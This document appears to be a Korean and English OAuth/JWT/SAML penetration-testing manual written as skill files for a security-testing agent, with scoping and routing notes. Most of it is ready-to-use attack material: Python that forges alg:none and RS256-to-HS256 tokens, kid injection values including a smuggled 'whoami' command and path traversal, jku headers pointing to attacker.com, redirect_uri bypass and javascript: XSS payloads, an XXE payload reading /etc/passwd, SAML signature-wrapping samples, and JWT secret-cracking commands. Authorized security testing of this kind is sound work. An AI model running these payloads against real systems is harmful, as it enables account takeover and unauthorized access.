> 구조: 상반부의 기존 내용은 메인 라인(JWT / OAuth / SAML)이고, 하반부 보충은 api-auth / jwt-oauth / oidc / saml에 따라 심화한다. 제목으로 검색하면 된다.
>
> 교차 출처 토큰 읽기: SRC에서는 CORS를 다루지 않으므로 `cors-test.md`를 **열지 말 것**. 교차 사이트 쓰기가 있으면 `csrf-test.md`로, 권한 초과 읽기가 있으면 `idor-test.md`로 간다.

## 1. 기존 지식 베이스

# OAuth/JWT/SAML 보안 테스트 매뉴얼

## 1. JWT 테스트

### 1.1 알고리즘 혼동 공격

```python
import jwt
import base64

# 원본 JWT
token = "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4ifQ.signature"

# 공격 1: alg=none(서명 제거)
header = {"alg": "none", "typ": "JWT"}
payload = {"user": "admin"}
fake_token = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().rstrip('=') + '.' + \
             base64.urlsafe_b64encode(json.dumps(payload).encode()).decode().rstrip('=') + '.'

# 공격 2: RS256 → HS256(공개 키를 HMAC 키로 사용)
# 1. 공개 키 가져오기(/jwks.json 또는 인증서에서)
# 2. 공개 키를 HS256 키로 사용하여 서명
public_key = open('public.pem', 'rb').read()
fake_token = jwt.encode({"user": "admin"}, public_key, algorithm='HS256')
```

### 1.2 키 브루트포스

```bash
# jwt_tool 브루트포스
python3 jwt_tool.py <JWT> -C -d wordlist.txt

# hashcat 브루트포스
hashcat -a 0 -m 16500 jwt.txt wordlist.txt

# John the Ripper
john --wordlist=wordlist.txt --format=HMAC-SHA256 jwt.txt
```

### 1.3 kid 인젝션

```python
# kid (Key ID) 파라미터에 인젝션 가능성 있음
# SQL 인젝션
header = {
    "alg": "HS256",
    "kid": "1' UNION SELECT 'secret'--"
}

# 경로 탐색
header = {
    "alg": "HS256",
    "kid": "../../../../../../dev/null"  # 빈 파일을 키로 사용
}

# 명령어 인젝션
header = {
    "alg": "HS256",
    "kid": "key.txt; whoami"
}
```

### 1.4 jku/x5u 헤더 변조

```python
# jku: JWK Set URL (공격자 서버를 가리킴)
header = {
    "alg": "RS256",
    "jku": "https://attacker.com/jwks.json",
    "kid": "attacker-key"
}

# 공격자 서버의 jwks.json
{
  "keys": [
    {
      "kty": "RSA",
      "kid": "attacker-key",
      "use": "sig",
      "n": "...",  # 공격자의 공개 키
      "e": "AQAB"
    }
  ]
}

# 공격자의 개인 키로 JWT 서명
```

### 1.5 exp 만료 시간 변조

```python
import jwt
import time

# exp를 미래 시간으로 변경
payload = {
    "user": "admin",
    "exp": int(time.time()) + 86400 * 365  # 1년 후 만료
}

# 서버가 서명을 검증하지 않으면 payload를 직접 수정
```

### 1.6 서명 제거

```bash
# 서명 부분을 제거하고 header.payload.만 유지
# 일부 구현은 서명 존재 여부를 확인하지 않을 수 있음

# 원본: eyJhbGci...header.eyJ1c2Vy...payload.c2lnbmF0dXJl...signature
# 수정: eyJhbGci...header.eyJ1c2Vy...payload.
```

---

## 2. OAuth 2.0 테스트

### 2.1 redirect_uri 우회

```bash
# 원본 인증 URL
https://oauth.target.com/authorize?
  client_id=CLIENT_ID&
  redirect_uri=https://target.com/callback&
  response_type=code&
  scope=read

# 우회 방법 1: 하위 디렉터리
redirect_uri=https://target.com/callback/../../attacker.com

# 우회 방법 2: 하위 도메인
redirect_uri=https://attacker.target.com/callback

# 우회 방법 3: 매개변수 오염
redirect_uri=https://target.com/callback?next=https://attacker.com

# 우회 방법 4: 오픈 리다이렉트 체인
redirect_uri=https://target.com/redirect?url=https://attacker.com

# 우회 방법 5: 도메인 혼동
redirect_uri=https://target.com.attacker.com
redirect_uri=https://target.com@attacker.com
redirect_uri=https://target.com%2eattacker.com

# 우회 방법 6: 프로토콜 혼동
redirect_uri=javascript:alert(document.domain)
redirect_uri=data:text/html,<script>alert(1)</script>
```

### 2.2 state 매개변수 테스트

```bash
# 테스트 1: state 파라미터 누락
# state 파라미터를 제거하고 인가가 여전히 완료되는지 관찰 → CSRF 위험

# 테스트 2: state 예측 가능
# 여러 번 인가하고 state에 규칙성(증가, 타임스탬프 등)이 있는지 관찰

# 테스트 3: state 재전송
# 이미 사용된 state로 다시 인가
```

### 2.3 인가 코드 재전송

```bash
# 1. 인가를 한 번 완료한 후 code 획득
# 2. code로 access_token 교환
# 3. 동일한 code로 다시 token 교환
# 성공하면 → 인가 코드 재사용 가능

curl -X POST "https://oauth.target.com/token" \
  -d "grant_type=authorization_code" \
  -d "code=USED_CODE" \
  -d "client_id=CLIENT_ID" \
  -d "client_secret=CLIENT_SECRET" \
  -d "redirect_uri=https://target.com/callback"
```

### 2.4 scope 권한 상승

```bash
# 요청 시 scope=read
# 인가 후 code를 변경해 token 교환 시 scope

curl -X POST "https://oauth.target.com/token" \
  -d "grant_type=authorization_code" \
  -d "code=AUTH_CODE" \
  -d "client_id=CLIENT_ID" \
  -d "client_secret=CLIENT_SECRET" \
  -d "redirect_uri=https://target.com/callback" \
  -d "scope=read write admin"  # 권한 상승
```

### 2.5 암시적 인가 흐름 토큰 누출

```bash
# Implicit Flow는 URL fragment로 token을 직접 반환
https://target.com/callback#access_token=TOKEN&token_type=Bearer

# 위험:
# 1. Referer 유출(외부 링크 접속 시)
# 2. 브라우저 기록
# 3. 로그 기록

# 테스트: 콜백 페이지에 외부 리소스 삽입
<img src="https://attacker.com/log">
# attacker.com 로그에 token이 포함된 Referer가 수신되는지 확인
```

### 2.6 PKCE 누락 테스트

```bash
# PKCE (Proof Key for Code Exchange)는 인가 코드 가로채기를 방지하는 데 사용됨

# 테스트: code_challenge 및 code_verifier 전송 안 함
# 1. 인가 시 code_challenge 없이
# 2. token 교환 시 code_verifier 없이
# 여전히 성공하면 → PKCE가 강제되지 않음
```

### 2.7 client_secret 누출

```bash
# JS 소스 확인
grep -r "client_secret" *.js
grep -r "clientSecret" *.js

# 모바일 APK 확인
apktool d app.apk
grep -r "client_secret" app/

# Git 이력 확인
git log -p | grep -i "client_secret"
```

---

## 3. SAML 테스트

### 3.1 서명 우회(XML 서명 래핑 공격)

```xml
<!-- 원본 SAML Response -->
<samlp:Response>
  <Assertion ID="original">
    <Subject>
      <NameID>victim@example.com</NameID>
    </Subject>
    <Signature>...</Signature>
  </Assertion>
</samlp:Response>

<!-- 공격: 악성 Assertion 삽입 -->
<samlp:Response>
  <Assertion ID="evil">
    <Subject>
      <NameID>attacker@example.com</NameID>
    </Subject>
  </Assertion>
  <Assertion ID="original">
    <Subject>
      <NameID>victim@example.com</NameID>
    </Subject>
    <Signature>...</Signature>
  </Assertion>
</samlp:Response>

<!-- 앱이 첫 번째 Assertion을 읽지만 두 번째 서명을 검증하면 → 우회 -->
```

### 3.2 어서션 변조

```xml
<!-- NameID 수정 -->
<NameID>admin@example.com</NameID>

<!-- 속성 수정 -->
<Attribute Name="role">
  <AttributeValue>admin</AttributeValue>
</Attribute>

<!-- 만료 시간 수정 -->
<Conditions NotBefore="2020-01-01" NotOnOrAfter="2030-01-01">
```

### 3.3 XXE 주입

```xml
<!-- SAML 요청에 XXE 주입 -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<samlp:AuthnRequest>
  <Issuer>&xxe;</Issuer>
</samlp:AuthnRequest>
```

### 3.4 주석 주입 절단

```xml
<!-- XML 주석을 이용한 서명 검증 절단 -->
<NameID>victim@example.com<!--</NameID>
<NameID>attacker@example.com</NameID>-->
```

---

## 4. 테스트 도구

### jwt_tool

```bash
# 설치
git clone https://github.com/ticarpi/jwt_tool
cd jwt_tool
python3 jwt_tool.py -h

# 모든 취약점 스캔
python3 jwt_tool.py <JWT> -M at

# 키 브루트포스
python3 jwt_tool.py <JWT> -C -d wordlist.txt

# payload 변조
python3 jwt_tool.py <JWT> -T
```

### Burp 플러그인

```
- JSON Web Tokens (JWT4B)
- SAML Raider
- OAuth Scanner
```

### Python 스크립트 예시

```python
import requests
import jwt

# JWT 테스트
def test_jwt_none_alg(token):
    """alg=none 공격 테스트"""
    header, payload, sig = token.split('.')
    
    # payload 디코딩
    import base64, json
    payload_data = json.loads(base64.urlsafe_b64decode(payload + '=='))
    
    # alg=none token 생성
    new_header = base64.urlsafe_b64encode(
        json.dumps({"alg": "none", "typ": "JWT"}).encode()
    ).decode().rstrip('=')
    new_payload = base64.urlsafe_b64encode(
        json.dumps(payload_data).encode()
    ).decode().rstrip('=')
    
    fake_token = f"{new_header}.{new_payload}."
    
    # 테스트
    r = requests.get("https://target.com/api/me",
                     headers={"Authorization": f"Bearer {fake_token}"})
    return r.status_code == 200

# OAuth redirect_uri 테스트
def test_redirect_uri_bypass(auth_url, payloads):
    """redirect_uri 우회 테스트"""
    for payload in payloads:
        test_url = auth_url.replace(
            "redirect_uri=https://target.com/callback",
            f"redirect_uri={payload}"
        )
        print(f"테스트: {payload}")
        # test_url을 수동으로 방문하여 공격자 도메인으로 리디렉션되는지 확인
```

---

## 2. 보충: api-auth-and-jwt-abuse

### api-auth-and-jwt-abuse

### API Auth and JWT Abuse — Token Trust, Header Tricks, and Rate Limits

## 1. TOKEN TRIAGE

Inspect:

- `alg`, `kid`, `jku`, `x5u`
- role, org, tenant, scope, or privilege claims
- issuer and audience mismatches
- reuse of mobile and web tokens across products

## 2. QUICK ATTACK PICKS

| Pattern | First Test |
|---|---|
| `alg:none` acceptance | unsigned token with trailing dot |
| RS256 confusion | switch to HS256 using public key as secret |
| `kid` lookup trust | path traversal or injection in `kid` |
| remote key fetch trust | attacker-controlled `jku` or `x5u` |
| weak secret | offline crack with targeted wordlists |

## 3. HIDDEN FIELDS AND BATCH ABUSE

### Mass assignment field picks

```text
role
isAdmin
admin
verified
plan
tier
permissions
org
owner
```

### Rate limit and batch abuse picks

```text
X-Forwarded-For: 1.2.3.4
X-Real-IP: 5.6.7.8
Forwarded: for=9.9.9.9
```

GraphQL or JSON batch abuse candidates:

- arrays of login mutations
- bulk object fetches with varying IDs
- repeated password reset or verification calls in one request

## 4. RATE LIMIT BYPASS FAMILIES

```text
X-Forwarded-For
X-Real-IP
Forwarded
User-Agent rotation
Path case / slash variants
```

## 5. NEXT ROUTING

- GraphQL 배칭 및 숨겨진 파라미터는: [graphql and hidden parameters](graphql-test.md)
- 기본 자격 증명 및 브루트포스 계획은: [authentication bypass](authbypass-test.md)
- JWT 및 OAuth 전체 깊이는: [jwt oauth token attacks](oauth-jwt-test.md)
- 브라우저 및 SSO 흐름의 OAuth 또는 OIDC 구성 결함은: [oauth oidc misconfiguration](oauth-jwt-test.md)
- 교차 출처 토큰 읽기: SRC에서는 CORS를 파지 않으므로 `cors-test.md`를 **열지 마세요**. 교차 사이트 쓰기가 있으면 `csrf-test.md`로, 권한 초월 읽기가 있으면 `idor-test.md`로 가세요

---

## 보충: jwt-oauth-token-attacks

### jwt-oauth-token-attacks

### JWT and OAuth 2.0 Token Attacks


## 1. JWT ANATOMY

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOjEyMzQsInJvbGUiOiJ1c2VyIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
└─────────────────────┘ └────────────────────────────┘ └──────────────────────────────────────────┘
         HEADER                     PAYLOAD                           SIGNATURE
```

**Decode in terminal**:
```bash
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9" | base64 -d
### → {"alg":"HS256","typ":"JWT"}

echo "eyJ1c2VySWQiOjEyMzQsInJvbGUiOiJ1c2VyIn0" | base64 -d
### → {"userId":1234,"role":"user"}
```

**Common claim targets** (modify to escalate):
```json
{
  "role": "admin",
  "isAdmin": true,
  "userId": OTHER_USER_ID,
  "email": "victim@target.com",
  "sub": "admin",
  "permissions": ["admin", "write", "delete"],
  "tier": "premium"
}
```

---

## 2. ATTACK 1 — ALGORITHM NONE (alg:none)

Server doesn't validate signature when algorithm is "none"/"None"/"NONE":

```bash
### Burp JWT Editor / python-jwt attack:
### Step 1: Decode header
echo '{"alg":"HS256","typ":"JWT"}' | base64 → old_header

### Step 2: Create new header
echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '/+' '_-'

### Step 3: Modify payload (e.g., role → admin):
echo -n '{"userId":1234,"role":"admin"}' | base64 | tr -d '=' | tr '/+' '_-'

### Step 4: Construct token with empty signature:
HEADER.PAYLOAD.
### OR:
HEADER.PAYLOAD
```

**Tool (jwt_tool)**:
```bash
python3 jwt_tool.py JWT_TOKEN -X a
### → automatically generates alg:none variants
```

---

## 3. ATTACK 2 — RS256 TO HS256 KEY CONFUSION

**When server uses RS256** (asymmetric — RSA private key signs, public key verifies):
- Server's public key is often discoverable (JWKS endpoint, `/certs`, source code)
- Attack: tell server "this is HS256" → server verifies HS256 HMAC using **the public key as secret**

```bash
### Step 1: Obtain public key (PEM format)
### From: /api/.well-known/jwks.json → convert to PEM
### From: /certs endpoint
### From: OpenSSL extraction from HTTPS cert

### Step 2: Use jwt_tool to sign with HS256 using public key as secret:
python3 jwt_tool.py JWT_TOKEN -X k -pk public_key.pem

### Step 3: Manually:
### Modify header: {"alg":"HS256","typ":"JWT"}
### Sign entire header.payload with HMAC-SHA256 using PEM public key bytes
```

---

## 4. ATTACK 3 — JWT SECRET BRUTE FORCE

HMAC-based JWTs (HS256/HS384/HS512) with weak secret:

```bash
### hashcat (fast):
hashcat -a 0 -m 16500 "JWT_TOKEN_HERE" /usr/share/wordlists/rockyou.txt

### john:
echo "JWT_TOKEN_HERE" > jwt.txt
john --format=HMAC-SHA256 --wordlist=/usr/share/wordlists/rockyou.txt jwt.txt

### jwt_tool:
python3 jwt_tool.py JWT_TOKEN -C -d /path/to/wordlist.txt
```

**Common weak secrets to test manually**:
```
secret, password, 123456, qwerty, changeme, your-256-bit-secret,
APP_NAME, app_name, production, jwt_secret, SECRET_KEY
```

---

## 5. ATTACK 4 — kid (Key ID) INJECTION

The `kid` header parameter specifies which key to use for verification. No sanitization = injection:

### kid SQL Injection
```json
{"alg":"HS256","kid":"' UNION SELECT 'attacker_controlled_key' FROM dual--"}
```
If backend queries SQL: `SELECT key FROM keys WHERE kid = 'INPUT'`  
Result: HMAC key = `'attacker_controlled_key'` → forge any payload signed with this value.

### kid Path Traversal (file read)
```json
{"alg":"HS256","kid":"../../../../dev/null"}
```
Server reads `/dev/null` as key → empty string → sign token with empty HMAC.

```json
{"alg":"HS256","kid":"../../../../etc/hostname"}
```
Server reads hostname as key → forge tokens signed with hostname string.

---

## 6. ATTACK 5 — jku / x5u Header Injection

`jku` points to JSON Web Key Set URL. If not whitelisted:
```json
{"alg":"RS256","jku":"https://attacker.com/malicious-jwks.json","kid":"my-key"}
```

**Setup**:
```bash
### Generate RSA key pair:
openssl genrsa -out private.pem 2048
openssl rsa -in private.pem -pubout -out public.pem

### Create JWKS:
python3 -c "
import json, base64, struct
### ... (use python-jwcrypto or jwt_tool to export JWKS)
"

### Host malicious JWKS at attacker.com/malicious-jwks.json
### Sign JWT with attacker's private key
### Server fetches attacker's JWKS → verifies with attacker's public key → accepts
```

**jwt_tool automation**:
```bash
python3 jwt_tool.py JWT -X s -ju https://attacker.com/malicious-jwks.json
```

---

## 7. OAUTH 2.0 — STATE PARAMETER MISSING (CSRF)

State parameter prevents CSRF in OAuth. If missing:

```
Attack:
1. Click "Login with Google" → OAuth starts → intercept the redirect URL:
   https://accounts.google.com/oauth2/auth?client_id=APP_ID&redirect_uri=https://target.com/callback&state=MISSING_OR_PREDICTABLE&code=...

2. Get the authorization code (stop before exchanging it)
3. Craft URL: https://target.com/oauth/callback?code=ATTACKER_CODE
4. Victim clicks that URL → their session binds to ATTACKER's OAuth identity
→ ACCOUNT TAKEOVER
```

---

## 8. OAUTH — REDIRECT_URI BYPASS

Authorization codes are sent to `redirect_uri`. If validation is weak:

### Open Redirect in redirect_uri
```
Original: redirect_uri=https://target.com/callback
Attack:   redirect_uri=https://target.com/callback/../../../attacker.com
          redirect_uri=https://attacker.com.target.com/callback
          redirect_uri=https://target.com@attacker.com/callback
```

### Partial Path Match
```
Whitelist: https://target.com/callback
Attack: https://target.com/callback%2f../admin (URL path confusion)
        https://target.com/callbackXSS (prefix match only)
```

### Localhost / Development Redirect
```
redirect_uri=http://localhost/steal
redirect_uri=urn:ietf:wg:oauth:2.0:oob  (mobile apps)
```

---

## 9. OAUTH — IMPLICIT FLOW TOKEN THEFT

Implicit flow: token sent in URL fragment `#access_token=...`

**Fragment leakage scenarios**:
- Redirect to attacker page: fragment accessible via `document.referrer` or via `<script>window.location.href</script>` in target page
- Open redirect: `redirect_uri=https://target.com/open-redirect?url=https://attacker.com` → token in fragment lands at attacker's page

---

## 10. OAUTH — SCOPE ESCALATION

Request broader scope than authorized in authorization code:
```
Authorized scope: read:profile
Attack: During token exchange, add scope=admin or scope=read:admin
→ Does server grant requested scope or issued scope?
```

---

## 11. TOKEN LEAKAGE VECTORS

### Referer Header
Token in URL → page loads external resource → Referer leaks token:
```
https://target.com/dashboard#access_token=TOKEN
→ HTML loads: <img src="https://analytics.third-party.com/track">
→ Referer: https://target.com/dashboard#access_token=TOKEN
→ analytics.third-party.com sees token in Referer logs
```

### Server Logs
Access tokens sent in query parameters are stored in:
```
/var/log/nginx/access.log
/var/log/apache2/access.log
ELB/ALB logs (AWS)
CloudFront logs
CDN logs
```

---

## 12. JWT TESTING CHECKLIST

```
□ Decode header + payload (base64 decode each part)
□ Identify algorithm: HS256/RS256/ES256/none
□ Modify payload fields (role, userId, isAdmin) → change signature too
□ Test alg:none → remove signature entirely
□ If RS256: find public key → attempt RS256→HS256 confusion
□ If HS256: brute force with hashcat/rockyou
□ Check kid parameter → try SQL injection + path traversal
□ Check jku/x5u header → redirect to attacker JWKS
□ 사용자가 제공한 세션에서는 logout 호출 금지, 「로그아웃 후 세션 유지」 테스트하지 않음. 직접 등록/익명으로 만든 테스트 계정은 로그아웃 후 티켓 무효화 여부 테스트 가능
□ Test expired token acceptance (exp claim)
□ Check for token in GET params (log leakage) vs header
```

---

## 13. OAUTH TESTING CHECKLIST

```
□ Check for state parameter in authorization request
□ Test redirect_uri manipulation (open redirect, prefix match, path confusion)
□ Can tokens be exchanged more than once?
□ Test scope escalation during token exchange
□ Implicit flow: check for token in Referer/history
□ PKCE: can code_challenge be bypassed or code_verifier be empty?
□ Check for authorization code reuse (code must be single-use)
□ Test account linking abuse: link OAuth to existing account with same email
□ Check OAuth provider confusion: use Apple ID to link where Google expected
```

---

## 보충: oauth-oidc-misconfiguration

### oauth-oidc-misconfiguration

### OAuth and OIDC Misconfiguration — Redirects, PKCE, Scopes, and Token Binding

## 1. WHEN TO LOAD THIS SKILL

Load when:

- The app supports `Login with Google`, GitHub, Microsoft, Okta, or other IdPs
- You see `authorize`, `callback`, `redirect_uri`, `code`, `state`, `nonce`, or `code_challenge`
- Mobile or SPA clients rely on OAuth or OIDC flows

For token cryptography and JWT header abuse, also load:

- [jwt oauth token attacks](oauth-jwt-test.md)

## 2. HIGH-VALUE MISCONFIGURATION CHECKS

| Theme | What to Check |
|---|---|
| `state` handling | missing, static, predictable, or not bound to user session |
| `redirect_uri` validation | prefix match, open redirect chaining, path confusion, localhost leftovers |
| PKCE | missing for public clients, code verifier not enforced, downgraded flow |
| OIDC `nonce` | missing or not validated on ID token return |
| token audience and issuer | weak `aud` / `iss` checks, cross-client token reuse |
| account binding | callback binds attacker identity to victim session |
| scope handling | broader scopes granted than the user or client should receive |

## 3. QUICK TRIAGE

1. 전체 흐름을 매핑하세요: authorize, callback, token exchange. 사용자가 제공한 세션에서는 로그아웃을 테스트하지 마세요.
2. 변경된 `state`, `nonce`, `redirect_uri`로 콜백 흐름을 재생하세요.
3. SPA, 모바일, 웹 클라이언트를 비교하여 더 약한 검증을 찾으세요.
4. 하나의 provider 계정을 다른 로컬 계정에 다시 바인딩할 수 있는지 확인하세요.

## 4. RELATED ROUTES

- 교차 출처 token 읽기: SRC는 CORS를 파지 않으므로 **열지 말 것** `cors-test.md`. 교차 사이트 쓰기가 있으면 `csrf-test.md`로, 권한 초과 읽기가 있으면 `idor-test.md`로
- XML federation 또는 enterprise SSO: [saml sso assertion attacks](oauth-jwt-test.md)
- CSRF가 많은 로그인 또는 바인딩 버그: [csrf cross site request forgery](csrf-test.md)

---

## 보충: saml-sso-assertion-attacks

### saml-sso-assertion-attacks

### SAML SSO and Assertion Attacks — Signature Validation, Binding, and Trust Confusion

## 1. WHEN TO LOAD THIS SKILL

Load when:

- Enterprise SSO uses SAML requests or responses
- You see `SAMLRequest`, `SAMLResponse`, XML assertions, or ACS endpoints
- Login flows involve an external IdP and browser POST/redirect binding

## 2. HIGH-VALUE MISCONFIGURATION CHECKS

| Theme | What to Check |
|---|---|
| signature validation | unsigned assertion accepted, wrong node signed, signature wrapping |
| audience and recipient | weak `Audience`, `Recipient`, `Destination`, or ACS validation |
| issuer trust | wrong IdP accepted or multi-tenant issuer confusion |
| replay and freshness | missing `InResponseTo`, weak `NotBefore` / `NotOnOrAfter` enforcement |
| account mapping | email-only binding, case folding, unverified attributes |
| XML parser behavior | XXE-like parser issues or unsafe transforms around SAML documents |

## 3. QUICK TRIAGE

1. Capture one full login round trip.
2. Inspect which XML nodes are signed and which attributes drive account binding.
3. Compare SP-initiated and IdP-initiated flows.
4. Test replay, altered attributes, and assertion placement confusion.

## 4. RELATED ROUTES

- XML parser attack depth: [xxe xml external entity](xxe-test.md)
- OAuth or OIDC SSO alternatives: [oauth oidc misconfiguration](oauth-jwt-test.md)
- Auth boundary issues after SSO: [authbypass authentication flaws](authbypass-test.md)
